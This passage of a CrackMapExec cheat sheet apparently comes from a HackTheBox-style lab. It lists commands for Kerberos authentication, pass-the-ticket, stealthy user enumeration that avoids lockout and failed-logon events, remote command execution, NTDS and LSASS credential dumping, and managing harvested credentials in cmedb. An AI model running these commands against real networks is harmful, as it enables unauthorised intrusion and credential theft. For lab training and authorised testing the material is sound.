Get IPv6 addresses from compromised hosts:
```bash
crackmapexec smb <TARGET> -u <USER> -p <PASS> -M get_netconnections
```
Then use the IPv6 address directly:
```bash
crackmapexec smb dead:beef::8c8a:5209:5876:537d -u <USER> -p <PASS> -x "ipconfig"
```
---
## Kerberos Authentication — Deep Dive
Kerberos auth in CME requires the target FQDN to resolve. Add entries to `/etc/hosts`:
```bash
echo -e "\n10.129.203.121 dc01.inlanefreight.htb dc01 inlanefreight inlanefreight.htb" | sudo tee -a /etc/hosts
```
### Username + Password + Kerberos
```bash
crackmapexec smb <TARGET> -u <USER> -p <PASS> --kerberos --shares
```
### User Enumeration via Kerberos
You can identify valid usernames by checking Kerberos error responses — and this does **NOT** increment the bad password counter:
```bash
crackmapexec smb <TARGET> -u user1 user2 user3 -p FakePassword --kerberos
```
Response meanings:
| Response | Meaning |
| --- | --- |
| `KDC_ERR_C_PRINCIPAL_UNKNOWN` | User doesn't exist |
| `KDC_ERR_PREAUTH_FAILED` | User exists, wrong password |
| `account vulnerable to asreproast attack` | ASREPRoastable (no pre-auth) |
This generates Event ID 4768 on the DC. No Event ID 4625 (failed logon) is created.
### AES Key Authentication
```bash
crackmapexec smb <TARGET> -u <USER> --aesKey <AES256_KEY>
```
Looks like normal Kerberos traffic. No NTLM auth, no password on the wire.
### ccache File — Pass the Ticket
```bash
# Get a TGT
getTGT.py <DOMAIN>/<USER>:'<PASSWORD>' -dc-ip <DC_IP>

# Set the ccache
export KRB5CCNAME=$(pwd)/<USER>.ccache

# Use it
crackmapexec smb <TARGET> --use-kcache
crackmapexec ldap <TARGET> --use-kcache
```
> MSSQL with Kerberos requires the FQDN as the target — it won't work with an IP address.
```bash
crackmapexec mssql dc01.inlanefreight.htb --use-kcache
```
Kerberos auth works with any CME option or module — `--shares`, `--ntds`, `-M lsassy`, etc.
---
## CMEDB — The Credential Database
CME stores every credential it encounters (used or dumped) in a SQLite database at `~/.cme/workspaces/default/`. The `cmedb` tool lets you browse, filter, export, and reuse them.
```bash
cmedb
```
### Workspaces
Separate databases per engagement:
```bash
cmedb> workspace create <NAME>
cmedb> workspace list
cmedb> workspace <NAME>              # switch to workspace
```
### Protocol Access
```bash
cmedb> proto smb                     # enter SMB database
cmedb (smb)> back                    # return to root
```
### Credentials
```bash
cmedb (smb)> creds                   # list all credentials
cmedb (smb)> creds <USERNAME>        # filter by username
cmedb (smb)> creds hash              # show only hash-based creds
cmedb (smb)> creds plaintext         # show only plaintext creds
cmedb (smb)> creds add <DOMAIN> <USER> <PASSWORD>    # manually add
cmedb (smb)> creds remove <CRED_ID>  # delete a credential
```
Use stored credentials directly with CME using their database ID:
```bash
crackmapexec smb <TARGET> -id <CRED_ID> -x whoami
```
### Hosts & Shares
```bash
cmedb (smb)> hosts                   # list all scanned hosts
cmedb (smb)> hosts <HOSTNAME>        # filter by hostname
cmedb (smb)> shares                  # list all discovered shares with read/write status
```
Host entries show: HostID, number of admin creds, IP, hostname, domain, OS, SMBv1, signing status.
### Import & Export
```bash
# Import from Empire (requires Empire REST API on 127.0.0.1:1337)
cmedb (smb)> import empire

# Export data
cmedb (smb)> export creds detailed creds.csv
cmedb (smb)> export hosts detailed hosts.csv
cmedb (smb)> export shares detailed shares.csv
cmedb (smb)> export local_admins detailed admins.csv
```
Export categories: `creds`, `hosts`, `local_admins`, `shares`. Format: `simple` or `detailed`.
